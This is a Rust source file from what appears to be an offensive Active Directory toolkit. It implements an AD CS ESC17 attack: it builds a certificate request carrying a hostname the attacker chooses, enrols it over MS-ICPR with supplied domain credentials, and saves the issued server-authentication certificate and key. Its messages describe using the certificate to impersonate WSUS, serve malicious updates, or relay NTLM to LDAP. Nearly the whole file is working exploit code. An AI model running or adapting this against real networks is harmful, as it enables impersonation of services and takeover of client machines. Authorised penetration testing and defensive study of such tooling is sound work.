//! **WS-ESC17-EXPLOIT.** AD CS ESC17 (Neff/Knüfer) — enrollee-supplies-subject on a
//! Server-Authentication template. End-to-end from CSR to an issued server-auth certificate:
//!
//! 1. Build a PKCS#10 CSR whose Subject Alternative Name carries an attacker-chosen `dNSName`
//!    (the FQDN of the TLS service to impersonate, e.g. `wsus.corp.local`).
//! 2. Submit the CSR via MS-ICPR (`ICertRequestD::CertServerRequest`, opnum 0) over sealed
//!    `\PIPE\cert` — same transport as `attack esc1`.
//! 3. Parse the CA response. Disposition 3 = ISSUED → cert DER returned; anything else is a policy
//!    rejection with the CA's `Denied by Policy Module …` string.
//! 4. Write the issued cert (DER) + key (PEM). Unlike ESC1 there is **no PKINIT leg**: a
//!    Server-Authentication EKU cannot drive a Kerberos AS-exchange. The cert is used to stand up
//!    or relay the impersonated TLS service (the documented chain is WSUS: serve a malicious update
//!    to a client, or relay the client's NTLM to LDAP).

use crate::ui;
use anyhow::Result;
use clap::Parser;

#[derive(Parser)]
pub(crate) struct Esc17Args {
    #[command(flatten)]
    pub auth: crate::shared_args::SmbAuth,
    /// CA name, e.g. corp-CA
    #[arg(long)]
    pub ca: String,
    /// Vulnerable template name (enrollee-supplies-subject + Server Authentication EKU), e.g. WebServer
    #[arg(long)]
    pub template: String,
    /// FQDN of the TLS service to impersonate — embedded as the certificate's dNSName SAN,
    /// e.g. wsus.corp.local
    #[arg(long)]
    pub dns: String,
    /// Output path for the issued cert (DER); the private key is written alongside as .key.pem
    #[arg(long, default_value = "esc17.crt")]
    pub out: String,
}

/// **WS-ESC17-EXPLOIT.** AD CS ESC17: build a PKCS#10 CSR whose SAN is an attacker-chosen dNSName,
/// enroll it on an enrollee-supplies-subject Server-Authentication template via MS-ICPR, and save
/// the issued server-auth cert + key for TLS-service impersonation.
///
/// Wrapped in a `StageChecklist` so the run-end card names the exact pipeline stage that stopped,
/// matching `attack esc1`. Five stages: `build CSR → SMB connect → submit ICPR → parse issue
/// response → write cert + key`.
pub(crate) async fn esc17(a: Esc17Args) -> Result<()> {
    let mut checklist = crate::ui::StageChecklist::new([
        "build CSR (dNSName SAN)",
        "SMB connect + IPC$ tree",
        "submit CSR via MS-ICPR",
        "parse CA issue response",
        "write cert + key",
    ]);
    let result = esc17_impl(a, &mut checklist).await;
    match &result {
        Ok(()) => checklist.render("ESC17 stages"),
        Err(e) => {
            let brief = format!("{e:#}")
                .lines()
                .next()
                .unwrap_or("failed")
                .chars()
                .take(80)
                .collect::<String>();
            checklist.mark_current_failed(brief);
            checklist.render("ESC17 stages (failed)");
        }
    }
    result
}

async fn esc17_impl(a: Esc17Args, checklist: &mut crate::ui::StageChecklist) -> Result<()> {
    use smb2_client::SmbClient;

    // Subject CN is cosmetic on a supplies-subject template — the dNSName SAN is what the CA honors
    // and what the resulting cert authenticates as. Derive a readable CN from the target host label.
    let subject = a.dns.split('.').next().unwrap_or("adhammer");
    let csr = adhammer_kerberos::csr::build_csr_dns_san(subject, &a.dns)?;
    let key_path = format!("{}.key.pem", a.out);
    adhammer_core::write_secret_artifact(
        std::path::Path::new(&key_path),
        adhammer_core::SecretArtifact::PrivateKey,
        csr.key_pem.as_bytes(),
    )?;
    checklist.record_ok(
        "build CSR (dNSName SAN)",
        format!("subject CN={subject}, SAN dNSName={}", a.dns),
    );
    ui::info(&format!(
        "CSR built (subject CN={subject}, SAN dNSName={})",
        a.dns
    ));

    let mut smb = SmbClient::connect(&a.auth.host).await?;
    smb.login(&a.auth.host, &a.auth.domain, &a.auth.user, &a.auth.password)
        .await?;
    smb.tree_connect(&format!("\\\\{}\\IPC$", a.auth.host))
        .await?;
    checklist.record_ok(
        "SMB connect + IPC$ tree",
        format!("\\\\{}\\IPC$", a.auth.host),
    );

    let r = dcerpc::icpr::request_cert(
        &mut smb,
        &a.ca,
        &a.template,
        &csr.der,
        &a.auth.domain,
        &a.auth.user,
        &a.auth.password,
        &a.auth.host,
    )
    .await?;
    checklist.record_ok(
        "submit CSR via MS-ICPR",
        format!("template={}, CA={}", a.template, a.ca),
    );

    // Disposition: 3 = ISSUED, 5 = UNDER SUBMISSION (pending).
    if r.disposition == 3 && !r.cert_der.is_empty() {
        checklist.record_ok(
            "parse CA issue response",
            format!("ISSUED ({} bytes cert DER)", r.cert_der.len()),
        );
        std::fs::write(&a.out, &r.cert_der)?;
        checklist.record_ok("write cert + key", format!("{} + {}", a.out, key_path));
        ui::ok(&format!(
            "ESC17: server-auth certificate ISSUED for dNSName {} → {} ({} bytes), key → {}",
            a.dns,
            a.out,
            r.cert_der.len(),
            key_path
        ));
        ui::note(&format!(
            "    the cert authenticates as {} — impersonate that TLS service to escalate.",
            a.dns
        ));
        ui::note("    documented chain (WSUS): serve a malicious update to a client, or relay the");
        ui::note(
            "    WSUS client's NTLM to LDAP for client takeover. Any TLS service whose clients",
        );
        ui::note("    trust this issuer may be impersonable.");
    } else {
        // Not-issued path — CA rejected. Surface the real reason (template not published, requires
        // approval, requester not permitted to enroll, or the template is not supplies-subject).
        anyhow::bail!(
            "enrollment not issued (disposition {}): {}",
            r.disposition,
            r.message
        );
    }
    Ok(())
}
